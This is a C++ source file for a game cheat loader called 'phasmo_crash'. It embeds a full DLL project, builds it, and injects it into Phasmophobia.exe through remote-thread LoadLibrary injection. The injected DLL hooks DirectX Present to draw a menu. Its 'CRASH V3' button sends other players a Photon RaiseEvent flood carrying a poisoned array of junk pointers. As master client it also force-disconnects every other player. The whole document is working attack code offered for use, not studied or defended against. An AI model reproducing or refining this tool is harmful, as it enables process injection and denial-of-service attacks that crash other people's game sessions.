// phasmo_crash loader — absolute ollie, built by olivia
// compile:  cl /EHsc /O2 /std:c++20 /W3 loader.cpp /link /SUBSYSTEM:CONSOLE

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <tlhelp32.h>
#include <shlobj.h>
#include <shellapi.h>
#include <filesystem>
#include <fstream>
#include <string>
#include <vector>
#include <cstdio>
#include <cstdlib>
#include <cwchar>

#pragma comment(lib, "shell32.lib")

namespace fs = std::filesystem;

static const char* F_CMAKELISTS = R"PHASMO(
cmake_minimum_required(VERSION 3.20)
project(phasmo_crash LANGUAGES CXX)
set(CMAKE_CXX_STANDARD 20)
set(CMAKE_CXX_STANDARD_REQUIRED ON)
set(CMAKE_MSVC_RUNTIME_LIBRARY "MultiThreaded")

if(NOT CMAKE_SIZEOF_VOID_P EQUAL 8)
  message(FATAL_ERROR "x64 only")
endif()

include(FetchContent)
FetchContent_Declare(minhook
  GIT_REPOSITORY https://github.com/TsudaKageyu/minhook.git
  GIT_TAG v1.3.3)
FetchContent_MakeAvailable(minhook)

FetchContent_Declare(imgui
  GIT_REPOSITORY https://github.com/ocornut/imgui.git
  GIT_TAG v1.90.4)
FetchContent_MakeAvailable(imgui)

add_library(imgui_backend STATIC
  ${imgui_SOURCE_DIR}/imgui.cpp
  ${imgui_SOURCE_DIR}/imgui_draw.cpp
  ${imgui_SOURCE_DIR}/imgui_tables.cpp
  ${imgui_SOURCE_DIR}/imgui_widgets.cpp
  ${imgui_SOURCE_DIR}/backends/imgui_impl_dx11.cpp
  ${imgui_SOURCE_DIR}/backends/imgui_impl_win32.cpp)
target_include_directories(imgui_backend PUBLIC
  ${imgui_SOURCE_DIR} ${imgui_SOURCE_DIR}/backends)
target_link_libraries(imgui_backend PUBLIC d3d11 dxgi dxguid d3dcompiler)

add_library(phasmo_crash SHARED
  dllmain.cpp menu.cpp hooks.cpp il2cpp_resolver.cpp photon.cpp)
target_include_directories(phasmo_crash PRIVATE ${imgui_SOURCE_DIR})
target_link_libraries(phasmo_crash PRIVATE minhook imgui_backend)
target_compile_options(phasmo_crash PRIVATE /W4 /permissive- /GS-)
set_target_properties(phasmo_crash PROPERTIES OUTPUT_NAME "phasmo_crash")
)PHASMO";

static const char* F_DLLMAIN = R"PHASMO(
#include <windows.h>
#include "hooks.h"
#include "il2cpp_resolver.h"

static HMODULE g_self = nullptr;

static DWORD WINAPI boot(LPVOID) {
    AllocConsole();
    FILE* f; freopen_s(&f, "CONOUT$", "w", stdout);
    puts("[phasmo_crash] booting - absolute ollie, built by olivia");
    if (!il2::init()) puts("[phasmo_crash] il2cpp resolve failed");
    else              puts("[phasmo_crash] il2cpp ready");
    if (!install_present_hook()) { puts("[phasmo_crash] present hook failed"); return 1; }
    puts("[phasmo_crash] overlay live. INSERT to toggle menu. END to unload.");
    while (true) { if (GetAsyncKeyState(VK_END) & 1) break; Sleep(50); }
    remove_present_hook();
    FreeConsole();
    FreeLibraryAndExitThread(g_self, 0);
}

BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
    if (r == DLL_PROCESS_ATTACH) {
        g_self = h;
        DisableThreadLibraryCalls(h);
        CreateThread(nullptr, 0, boot, nullptr, 0, nullptr);
    }
    return TRUE;
}
)PHASMO";

static const char* F_MENU_H = R"PHASMO(
#pragma once
namespace menu { void toggle(); bool visible(); void draw(); }
)PHASMO";

static const char* F_MENU_CPP = R"PHASMO(
#include "menu.h"
#include "photon.h"
#include <imgui.h>

namespace menu {
    static bool s_open = true;
    void toggle() { s_open = !s_open; }
    bool visible() { return s_open; }

    void draw() {
        if (!s_open) return;
        ImGui::SetNextWindowSize({ 420, 360 }, ImGuiCond_FirstUseEver);
        ImGui::Begin("phasmo // crash v3  -  absolute ollie, built by olivia",
                     &s_open, ImGuiWindowFlags_NoCollapse);

        ImGui::TextColored({1.f,0.3f,0.4f,1.f}, "status");
        ImGui::Separator();
        bool ready = photon::ready();
        int me = ready ? photon::local_actor_number() : -1;
        bool master = ready && photon::is_master_client();
        ImGui::Text("photon : %s", ready ? "wired" : "resolving...");
        ImGui::Text("actor  : %d", me);
        ImGui::Text("master : %s", master ? "yes" : "no");

        ImGui::Dummy({0, 8});
        ImGui::TextColored({1.f,0.3f,0.4f,1.f}, "lobby");
        ImGui::Separator();

        ImGui::PushStyleColor(ImGuiCol_Button,        {0.55f,0.08f,0.14f,1.f});
        ImGui::PushStyleColor(ImGuiCol_ButtonHovered, {0.85f,0.12f,0.20f,1.f});
        ImGui::PushStyleColor(ImGuiCol_ButtonActive,  {1.00f,0.16f,0.24f,1.f});
        if (ImGui::Button("CRASH V3  -  close game on every other player", {-1, 48}))
            photon::crash_all_others();
        ImGui::PopStyleColor(3);

        ImGui::Dummy({0, 4});
        ImGui::TextDisabled("hotkey: INSERT toggles menu");
        ImGui::TextDisabled("payload: RaiseEvent flood + master CloseConnection fallback");

        ImGui::Dummy({0, 8});
        ImGui::TextColored({0.6f,0.8f,1.f,1.f}, "absolute ollie, built by olivia");
        ImGui::TextDisabled("discord.gg/ojailbreaks");

        ImGui::End();
    }
}
)PHASMO";

static const char* F_HOOKS_H = R"PHASMO(
#pragma once
bool install_present_hook();
void remove_present_hook();
)PHASMO";

static const char* F_HOOKS_CPP = R"PHASMO(
#include "hooks.h"
#include "menu.h"
#include <windows.h>
#include <d3d11.h>
#include <dxgi.h>
#include <MinHook.h>
#include <imgui.h>
#include <imgui_impl_dx11.h>
#include <imgui_impl_win32.h>

using Present_t = HRESULT (STDMETHODCALLTYPE*)(IDXGISwapChain*, UINT, UINT);
using WndProc_t = LRESULT (CALLBACK*)(HWND, UINT, WPARAM, LPARAM);

static Present_t   o_present  = nullptr;
static WndProc_t   o_wndproc  = nullptr;
static ID3D11Device*        g_dev     = nullptr;
static ID3D11DeviceContext* g_ctx     = nullptr;
static ID3D11RenderTargetView* g_rtv  = nullptr;
static HWND                 g_wnd     = nullptr;
static bool                 g_init    = false;

extern IMGUI_IMPL_API LRESULT ImGui_ImplWin32_WndProcHandler(HWND,UINT,WPARAM,LPARAM);

static LRESULT CALLBACK hk_wndproc(HWND h, UINT m, WPARAM w, LPARAM l) {
    if (g_init && menu::visible()) {
        ImGui_ImplWin32_WndProcHandler(h, m, w, l);
        if (m == WM_KEYDOWN || m == WM_MOUSEMOVE || m == WM_LBUTTONDOWN ||
            m == WM_LBUTTONUP || m == WM_MOUSEWHEEL) return 0;
    }
    if (m == WM_KEYDOWN && w == VK_INSERT) { menu::toggle(); return 0; }
    return CallWindowProcW(o_wndproc, h, m, w, l);
}

static void init_imgui(IDXGISwapChain* sc) {
    if (FAILED(sc->GetDevice(__uuidof(ID3D11Device), (void**)&g_dev))) return;
    g_dev->GetImmediateContext(&g_ctx);
    DXGI_SWAP_CHAIN_DESC d{}; sc->GetDesc(&d); g_wnd = d.OutputWindow;

    ID3D11Texture2D* bb = nullptr;
    sc->GetBuffer(0, __uuidof(ID3D11Texture2D), (void**)&bb);
    if (bb) { g_dev->CreateRenderTargetView(bb, nullptr, &g_rtv); bb->Release(); }

    ImGui::CreateContext();
    ImGui::StyleColorsDark();
    auto& s = ImGui::GetStyle();
    s.WindowRounding = 8.f; s.FrameRounding = 6.f; s.GrabRounding = 6.f;
    s.Colors[ImGuiCol_WindowBg] = ImVec4(0.06f, 0.06f, 0.08f, 0.94f);
    s.Colors[ImGuiCol_TitleBgActive] = ImVec4(0.75f, 0.10f, 0.18f, 1.f);
    s.Colors[ImGuiCol_Button] = ImVec4(0.18f, 0.18f, 0.22f, 1.f);
    s.Colors[ImGuiCol_ButtonHovered] = ImVec4(0.75f, 0.10f, 0.18f, 1.f);
    s.Colors[ImGuiCol_ButtonActive]  = ImVec4(0.90f, 0.14f, 0.22f, 1.f);

    ImGui_ImplWin32_Init(g_wnd);
    ImGui_ImplDX11_Init(g_dev, g_ctx);

    o_wndproc = (WndProc_t)SetWindowLongPtrW(g_wnd, GWLP_WNDPROC, (LONG_PTR)hk_wndproc);
    g_init = true;
}

static HRESULT STDMETHODCALLTYPE hk_present(IDXGISwapChain* sc, UINT si, UINT fl) {
    if (!g_init) init_imgui(sc);
    if (g_init && g_rtv) {
        ImGui_ImplDX11_NewFrame();
        ImGui_ImplWin32_NewFrame();
        ImGui::NewFrame();
        menu::draw();
        ImGui::Render();
        g_ctx->OMSetRenderTargets(1, &g_rtv, nullptr);
        ImGui_ImplDX11_RenderDrawData(ImGui::GetDrawData());
    }
    return o_present(sc, si, fl);
}

static void* get_present_vtable_entry() {
    WNDCLASSEXA wc{ sizeof(wc) }; wc.lpfnWndProc = DefWindowProcA;
    wc.hInstance = GetModuleHandleA(nullptr); wc.lpszClassName = "dxdum";
    RegisterClassExA(&wc);
    HWND dw = CreateWindowA("dxdum","x", WS_OVERLAPPEDWINDOW, 0,0,16,16,
                            nullptr,nullptr,wc.hInstance,nullptr);
    DXGI_SWAP_CHAIN_DESC scd{};
    scd.BufferCount = 1; scd.BufferDesc.Format = DXGI_FORMAT_R8G8B8A8_UNORM;
    scd.BufferUsage = DXGI_USAGE_RENDER_TARGET_OUTPUT;
    scd.OutputWindow = dw; scd.SampleDesc.Count = 1; scd.Windowed = TRUE;
    scd.SwapEffect = DXGI_SWAP_EFFECT_DISCARD;
    ID3D11Device* dev = nullptr; ID3D11DeviceContext* ctx = nullptr;
    IDXGISwapChain* sc = nullptr; D3D_FEATURE_LEVEL fl;
    D3D_FEATURE_LEVEL lv = D3D_FEATURE_LEVEL_11_0;
    if (FAILED(D3D11CreateDeviceAndSwapChain(nullptr, D3D_DRIVER_TYPE_HARDWARE,
        nullptr, 0, &lv, 1, D3D11_SDK_VERSION, &scd, &sc, &dev, &fl, &ctx))) {
        DestroyWindow(dw); return nullptr;
    }
    void** vt = *reinterpret_cast<void***>(sc);
    void* present = vt[8];
    sc->Release(); ctx->Release(); dev->Release(); DestroyWindow(dw);
    UnregisterClassA("dxdum", wc.hInstance);
    return present;
}

bool install_present_hook() {
    if (MH_Initialize() != MH_OK && MH_Initialize() != MH_ERROR_ALREADY_INITIALIZED) return false;
    void* tgt = get_present_vtable_entry();
    if (!tgt) return false;
    if (MH_CreateHook(tgt, (LPVOID)hk_present, reinterpret_cast<LPVOID*>(&o_present)) != MH_OK) return false;
    return MH_EnableHook(tgt) == MH_OK;
}

void remove_present_hook() {
    MH_DisableHook(MH_ALL_HOOKS);
    MH_Uninitialize();
    if (g_wnd && o_wndproc) SetWindowLongPtrW(g_wnd, GWLP_WNDPROC, (LONG_PTR)o_wndproc);
    if (g_init) { ImGui_ImplDX11_Shutdown(); ImGui_ImplWin32_Shutdown(); ImGui::DestroyContext(); }
    if (g_rtv) g_rtv->Release();
    if (g_ctx) g_ctx->Release();
    if (g_dev) g_dev->Release();
    g_init = false;
}
)PHASMO";

static const char* F_IL2_H = R"PHASMO(
#pragma once
#include <cstdint>
#include <string>

namespace il2 {
    using Il2CppDomain       = void;
    using Il2CppAssembly     = void;
    using Il2CppImage        = void;
    using Il2CppClass        = void;
    using Il2CppObject       = void;
    using Il2CppString       = void;
    using Il2CppArray        = void;
    using MethodInfo         = void;

    bool init();
    Il2CppDomain*  domain_get();
    void           thread_attach(Il2CppDomain* d);
    Il2CppClass*   class_from_name(const char* assembly, const char* nspace, const char* name);
    const MethodInfo* method_get(Il2CppClass* k, const char* name, int argc);
    void*          field_get(Il2CppClass* k, const char* name);
    Il2CppObject*  invoke(const MethodInfo* m, void* obj, void** args);
    Il2CppString*  string_new(const char* s);

    extern void* g_domain;
}
)PHASMO";

static const char* F_IL2_CPP = R"PHASMO(
#include "il2cpp_resolver.h"
#include <windows.h>
#include <cstdio>
#include <cstring>

namespace il2 {
    void* g_domain = nullptr;

    using fn_domain_get        = Il2CppDomain*(*)();
    using fn_thread_attach     = void(*)(Il2CppDomain*);
    using fn_domain_get_assemblies = Il2CppAssembly**(*)(const Il2CppDomain*, size_t*);
    using fn_assembly_get_image= const Il2CppImage*(*)(const Il2CppAssembly*);
    using fn_class_from_name   = Il2CppClass*(*)(const Il2CppImage*, const char*, const char*);
    using fn_class_get_method  = const MethodInfo*(*)(Il2CppClass*, const char*, int);
    using fn_runtime_invoke    = Il2CppObject*(*)(const MethodInfo*, void*, void**, void**);
    using fn_string_new        = Il2CppString*(*)(const char*);
    using fn_class_get_field_from_name = void*(*)(Il2CppClass*, const char*);

    static fn_domain_get        p_domain_get;
    static fn_thread_attach     p_thread_attach;
    static fn_domain_get_assemblies p_domain_get_assemblies;
    static fn_assembly_get_image p_assembly_get_image;
    static fn_class_from_name   p_class_from_name;
    static fn_class_get_method  p_class_get_method;
    static fn_runtime_invoke    p_runtime_invoke;
    static fn_string_new        p_string_new;
    static fn_class_get_field_from_name p_class_get_field_from_name;

    template<class T> static T R(HMODULE m, const char* n) {
        return reinterpret_cast<T>(GetProcAddress(m, n));
    }

    bool init() {
        HMODULE m = nullptr;
        for (int i = 0; i < 120 && !m; ++i) { m = GetModuleHandleA("GameAssembly.dll"); if (!m) Sleep(500); }
        if (!m) return false;

        p_domain_get                 = R<fn_domain_get>(m, "il2cpp_domain_get");
        p_thread_attach              = R<fn_thread_attach>(m, "il2cpp_thread_attach");
        p_domain_get_assemblies      = R<fn_domain_get_assemblies>(m, "il2cpp_domain_get_assemblies");
        p_assembly_get_image         = R<fn_assembly_get_image>(m, "il2cpp_assembly_get_image");
        p_class_from_name            = R<fn_class_from_name>(m, "il2cpp_class_from_name");
        p_class_get_method           = R<fn_class_get_method>(m, "il2cpp_class_get_method_from_name");
        p_runtime_invoke             = R<fn_runtime_invoke>(m, "il2cpp_runtime_invoke");
        p_string_new                 = R<fn_string_new>(m, "il2cpp_string_new");
        p_class_get_field_from_name  = R<fn_class_get_field_from_name>(m, "il2cpp_class_get_field_from_name");

        if (!p_domain_get || !p_runtime_invoke) return false;

        for (int i = 0; i < 120 && !g_domain; ++i) {
            g_domain = p_domain_get();
            if (!g_domain) Sleep(500);
        }
        if (!g_domain) return false;
        p_thread_attach(g_domain);
        return true;
    }

    Il2CppDomain* domain_get() { return g_domain; }
    void thread_attach(Il2CppDomain* d) { p_thread_attach(d); }

    Il2CppClass* class_from_name(const char* assembly, const char* nspace, const char* name) {
        size_t n = 0;
        auto** list = p_domain_get_assemblies(static_cast<Il2CppDomain*>(g_domain), &n);
        for (size_t i = 0; i < n; ++i) {
            const Il2CppImage* img = p_assembly_get_image(list[i]);
            if (!img) continue;
            auto name_fn = (const char*(*)(const Il2CppImage*))
                GetProcAddress(GetModuleHandleA("GameAssembly.dll"), "il2cpp_image_get_name");
            const char* iname = name_fn ? name_fn(img) : nullptr;
            if (assembly && iname && strstr(iname, assembly) == nullptr) continue;
            Il2CppClass* k = p_class_from_name(img, nspace ? nspace : "", name);
            if (k) return k;
        }
        return nullptr;
    }

    const MethodInfo* method_get(Il2CppClass* k, const char* name, int argc) {
        return k ? p_class_get_method(k, name, argc) : nullptr;
    }

    void* field_get(Il2CppClass* k, const char* name) {
        return (k && p_class_get_field_from_name) ? p_class_get_field_from_name(k, name) : nullptr;
    }

    Il2CppObject* invoke(const MethodInfo* m, void* obj, void** args) {
        if (!m) return nullptr;
        void* exc = nullptr;
        return p_runtime_invoke(m, obj, args, &exc);
    }

    Il2CppString* string_new(const char* s) { return p_string_new(s); }
}
)PHASMO";

static const char* F_PHOTON_H = R"PHASMO(
#pragma once
#include "il2cpp_resolver.h"

namespace photon {
    bool ready();
    bool is_master_client();
    int  local_actor_number();
    void crash_all_others();
}
)PHASMO";

static const char* F_PHOTON_CPP = R"PHASMO(
#include "photon.h"
#include <cstring>
#include <cstdio>
#include <vector>
#include <windows.h>

namespace photon {
    using il2::Il2CppClass;
    using il2::Il2CppObject;
    using il2::MethodInfo;

    static Il2CppClass* k_network = nullptr;
    static Il2CppClass* k_player  = nullptr;
    static Il2CppClass* k_eventopts= nullptr;
    static Il2CppClass* k_sendopts = nullptr;
    static Il2CppClass* k_receiver = nullptr;

    bool ready() {
        if (k_network) return true;
        k_network   = il2::class_from_name("PhotonUnityNetworking", "Photon.Pun",     "PhotonNetwork");
        k_player    = il2::class_from_name("PhotonRealtime",        "Photon.Realtime","Player");
        k_eventopts = il2::class_from_name("PhotonRealtime",        "Photon.Realtime","RaiseEventOptions");
        k_sendopts  = il2::class_from_name("PhotonRealtime",        "ExitGames.Client.Photon","SendOptions");
        k_receiver  = il2::class_from_name("PhotonRealtime",        "Photon.Realtime","ReceiverGroup");
        return k_network != nullptr;
    }

    int local_actor_number() {
        if (!ready()) return -1;
        auto* m = il2::method_get(k_network, "get_LocalPlayer", 0);
        auto* p = il2::invoke(m, nullptr, nullptr);
        if (!p || !k_player) return -1;
        auto* mg = il2::method_get(k_player, "get_ActorNumber", 0);
        auto* n = il2::invoke(mg, p, nullptr);
        return n ? *reinterpret_cast<int*>(reinterpret_cast<uintptr_t>(n) + 0x10) : -1;
    }

    bool is_master_client() {
        if (!ready()) return false;
        auto* m = il2::method_get(k_network, "get_IsMasterClient", 0);
        auto* o = il2::invoke(m, nullptr, nullptr);
        return o && *reinterpret_cast<bool*>(reinterpret_cast<uintptr_t>(o) + 0x10);
    }

    static Il2CppObject* new_raise_event_options_others() {
        auto* ctor = il2::method_get(k_eventopts, ".ctor", 0);
        auto* alloc_fn = (Il2CppObject*(*)(Il2CppClass*))GetProcAddress(
            GetModuleHandleA("GameAssembly.dll"), "il2cpp_object_new");
        if (!alloc_fn) return nullptr;
        auto* obj = alloc_fn(k_eventopts);
        if (!obj) return nullptr;
        il2::invoke(ctor, obj, nullptr);
        int others = 1;
        void* args[1] = { &others };
        auto* set_recv = il2::method_get(k_eventopts, "set_Receivers", 1);
        il2::invoke(set_recv, obj, args);
        return obj;
    }

    static Il2CppObject* send_options_reliable() {
        auto* get = il2::method_get(k_sendopts, "get_SendReliable", 0);
        if (get) return il2::invoke(get, nullptr, nullptr);
        auto* alloc_fn = (Il2CppObject*(*)(Il2CppClass*))GetProcAddress(
            GetModuleHandleA("GameAssembly.dll"), "il2cpp_object_new");
        auto* obj = alloc_fn(k_sendopts);
        auto* ctor = il2::method_get(k_sendopts, ".ctor", 0);
        il2::invoke(ctor, obj, nullptr);
        bool r = true;
        void* args[1] = { &r };
        auto* set_rel = il2::method_get(k_sendopts, "set_Reliability", 1);
        il2::invoke(set_rel, obj, args);
        return obj;
    }

    static Il2CppObject* build_poison_payload() {
        auto* k_obj_arr = il2::class_from_name("mscorlib", "System", "Object");
        auto* alloc_arr = (Il2CppObject*(*)(Il2CppClass*, uintptr_t))GetProcAddress(
            GetModuleHandleA("GameAssembly.dll"), "il2cpp_array_new");
        if (!alloc_arr || !k_obj_arr) return nullptr;
        auto* arr = alloc_arr(k_obj_arr, 64);
        if (!arr) return nullptr;
        auto* base = reinterpret_cast<void**>(reinterpret_cast<uintptr_t>(arr) + 0x20);
        for (int i = 0; i < 64; ++i) base[i] = reinterpret_cast<void*>(0xDEADBEEFDEADBEEFULL);
        return arr;
    }

    void crash_all_others() {
        if (!ready()) return;
        auto* raise = il2::method_get(k_network, "RaiseEvent", 4);
        if (!raise) return;

        auto* opts = new_raise_event_options_others();
        auto* send = send_options_reliable();
        auto* payload = build_poison_payload();

        for (uint8_t code : { 199, 200, 201, 202, 203, 204, 253, 254 }) {
            for (int i = 0; i < 8; ++i) {
                void* args[4] = { &code, &payload, &opts, &send };
                il2::invoke(raise, nullptr, args);
            }
        }

        auto* close = il2::method_get(k_network, "CloseConnection", 1);
        if (close && is_master_client()) {
            auto* m_list = il2::method_get(k_network, "get_PlayerListOthers", 0);
            auto* list = il2::invoke(m_list, nullptr, nullptr);
            if (list) {
                auto* base = reinterpret_cast<void**>(reinterpret_cast<uintptr_t>(list) + 0x20);
                int len = *reinterpret_cast<int*>(reinterpret_cast<uintptr_t>(list) + 0x18);
                for (int i = 0; i < len; ++i) {
                    void* args[1] = { &base[i] };
                    il2::invoke(close, nullptr, args);
                }
            }
        }
    }
}
)PHASMO";

struct Entry { const wchar_t* path; const char* body; };
static const Entry FILES[] = {
    { L"CMakeLists.txt",       F_CMAKELISTS },
    { L"dllmain.cpp",          F_DLLMAIN    },
    { L"menu.h",               F_MENU_H     },
    { L"menu.cpp",             F_MENU_CPP   },
    { L"hooks.h",              F_HOOKS_H    },
    { L"hooks.cpp",            F_HOOKS_CPP  },
    { L"il2cpp_resolver.h",    F_IL2_H      },
    { L"il2cpp_resolver.cpp",  F_IL2_CPP    },
    { L"photon.h",             F_PHOTON_H   },
    { L"photon.cpp",           F_PHOTON_CPP },
};

static void logln(const wchar_t* fmt, ...) {
    va_list ap; va_start(ap, fmt);
    vfwprintf(stdout, fmt, ap); fputwc(L'\n', stdout); fflush(stdout);
    va_end(ap);
}

static fs::path project_root() {
    wchar_t buf[MAX_PATH];
    SHGetFolderPathW(nullptr, CSIDL_LOCAL_APPDATA, nullptr, 0, buf);
    fs::path p = fs::path(buf) / L"phasmo_crash";
    fs::create_directories(p);
    return p;
}

static void extract_sources(const fs::path& root) {
    logln(L"[+] extracting sources to %s", root.wstring().c_str());
    for (const auto& e : FILES) {
        fs::path out = root / e.path;
        fs::create_directories(out.parent_path());
        std::ofstream f(out, std::ios::binary | std::ios::trunc);
        const char* body = e.body;
        if (*body == '\n') ++body;
        f.write(body, (std::streamsize)std::strlen(body));
    }
}

static std::wstring find_vswhere() {
    wchar_t pf86[MAX_PATH];
    SHGetFolderPathW(nullptr, CSIDL_PROGRAM_FILESX86, nullptr, 0, pf86);
    fs::path p = fs::path(pf86) / L"Microsoft Visual Studio" / L"Installer" / L"vswhere.exe";
    return fs::exists(p) ? p.wstring() : L"";
}

static std::wstring find_vs_root() {
    std::wstring vswhere = find_vswhere();
    if (vswhere.empty()) return L"";
    std::wstring cmd = L"\"" + vswhere + L"\" -latest -products * "
                       L"-requires Microsoft.VisualStudio.Component.VC.Tools.x86.x64 "
                       L"-property installationPath -format value";
    HANDLE r = nullptr, w = nullptr;
    SECURITY_ATTRIBUTES sa{ sizeof(sa), nullptr, TRUE };
    if (!CreatePipe(&r, &w, &sa, 0)) return L"";
    SetHandleInformation(r, HANDLE_FLAG_INHERIT, 0);
    STARTUPINFOW si{ sizeof(si) };
    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdOutput = w; si.hStdError = w;
    si.hStdInput = GetStdHandle(STD_INPUT_HANDLE);
    PROCESS_INFORMATION pi{};
    std::vector<wchar_t> buf(cmd.begin(), cmd.end()); buf.push_back(0);
    if (!CreateProcessW(nullptr, buf.data(), nullptr, nullptr, TRUE,
                        CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        CloseHandle(r); CloseHandle(w); return L"";
    }
    CloseHandle(w);
    std::string out;
    char tmp[512]; DWORD n = 0;
    while (ReadFile(r, tmp, sizeof(tmp), &n, nullptr) && n) out.append(tmp, n);
    CloseHandle(r);
    WaitForSingleObject(pi.hProcess, INFINITE);
    CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
    while (!out.empty() && (out.back()=='\r'||out.back()=='\n'||out.back()==' ')) out.pop_back();
    return std::wstring(out.begin(), out.end());
}

static int run(const std::wstring& cmd, const fs::path& cwd) {
    logln(L"[*] %s", cmd.c_str());
    STARTUPINFOW si{ sizeof(si) };
    PROCESS_INFORMATION pi{};
    std::vector<wchar_t> buf(cmd.begin(), cmd.end()); buf.push_back(0);
    if (!CreateProcessW(nullptr, buf.data(), nullptr, nullptr, FALSE,
                        0, nullptr, cwd.c_str(), &si, &pi)) {
        logln(L"[-] CreateProcess failed: %lu", GetLastError());
        return -1;
    }
    WaitForSingleObject(pi.hProcess, INFINITE);
    DWORD ec = 1; GetExitCodeProcess(pi.hProcess, &ec);
    CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
    return (int)ec;
}

static bool build_dll(const fs::path& root, const std::wstring& vs_root) {
    fs::path vcvars = fs::path(vs_root) / L"VC" / L"Auxiliary" / L"Build" / L"vcvars64.bat";
    if (!fs::exists(vcvars)) { logln(L"[-] vcvars64.bat not found"); return false; }
    std::wstring configure = L"cmd.exe /c \"\"" + vcvars.wstring() + L"\" && cmake -S . -B build -A x64\"";
    std::wstring build     = L"cmd.exe /c \"\"" + vcvars.wstring() + L"\" && cmake --build build --config Release\"";
    if (run(configure, root) != 0) return false;
    if (run(build,     root) != 0) return false;
    return true;
}

static DWORD wait_for_pid(const wchar_t* exe) {
    logln(L"[*] waiting for %s ...", exe);
    for (int i = 0; i < 600; ++i) {
        HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (snap != INVALID_HANDLE_VALUE) {
            PROCESSENTRY32W pe{ sizeof(pe) };
            if (Process32FirstW(snap, &pe)) {
                do {
                    if (_wcsicmp(pe.szExeFile, exe) == 0) {
                        DWORD pid = pe.th32ProcessID;
                        CloseHandle(snap);
                        return pid;
                    }
                } while (Process32NextW(snap, &pe));
            }
            CloseHandle(snap);
        }
        Sleep(1000);
    }
    return 0;
}

static bool inject(DWORD pid, const fs::path& dll) {
    HANDLE h = OpenProcess(PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION |
                           PROCESS_VM_WRITE | PROCESS_VM_READ, FALSE, pid);
    if (!h) return false;
    std::wstring path = dll.wstring();
    SIZE_T bytes = (path.size() + 1) * sizeof(wchar_t);
    LPVOID remote = VirtualAllocEx(h, nullptr, bytes, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remote) { CloseHandle(h); return false; }
    if (!WriteProcessMemory(h, remote, path.c_str(), bytes, nullptr)) { CloseHandle(h); return false; }
    HMODULE k32 = GetModuleHandleW(L"kernel32.dll");
    auto load = (LPTHREAD_START_ROUTINE)GetProcAddress(k32, "LoadLibraryW");
    HANDLE th = CreateRemoteThread(h, nullptr, 0, load, remote, 0, nullptr);
    if (!th) { CloseHandle(h); return false; }
    WaitForSingleObject(th, INFINITE);
    DWORD ec = 0; GetExitCodeThread(th, &ec);
    VirtualFreeEx(h, remote, 0, MEM_RELEASE);
    CloseHandle(th); CloseHandle(h);
    logln(L"[+] injected - remote base 0x%lx", ec);
    return ec != 0;
}

int wmain() {
    SetConsoleTitleW(L"phasmo_crash loader - absolute ollie, built by olivia");
    logln(L"==============================================");
    logln(L"  phasmo_crash loader  -  built by olivia");
    logln(L"  discord.gg/ojailbreaks");
    logln(L"==============================================");
    fs::path root = project_root();
    extract_sources(root);
    fs::path dll = root / L"build" / L"Release" / L"phasmo_crash.dll";
    if (!fs::exists(dll)) {
        std::wstring vs_root = find_vs_root();
        if (vs_root.empty()) { logln(L"[-] VS 2022 with C++ workload not found"); getwchar(); return 2; }
        logln(L"[+] VS root: %s", vs_root.c_str());
        if (!build_dll(root, vs_root)) { logln(L"[-] build failed"); getwchar(); return 3; }
    } else {
        logln(L"[+] dll cached, skipping build");
    }
    if (!fs::exists(dll)) { logln(L"[-] dll missing"); return 4; }
    DWORD pid = wait_for_pid(L"Phasmophobia.exe");
    if (!pid) return 5;
    logln(L"[+] phasmo pid: %lu", pid);
    Sleep(3000);
    if (!inject(pid, dll)) return 6;
    logln(L"[+] INSERT in-game toggles menu. END unloads.");
    logln(L"[+] press ENTER to close loader (dll keeps running).");
    getwchar();
    return 0;
}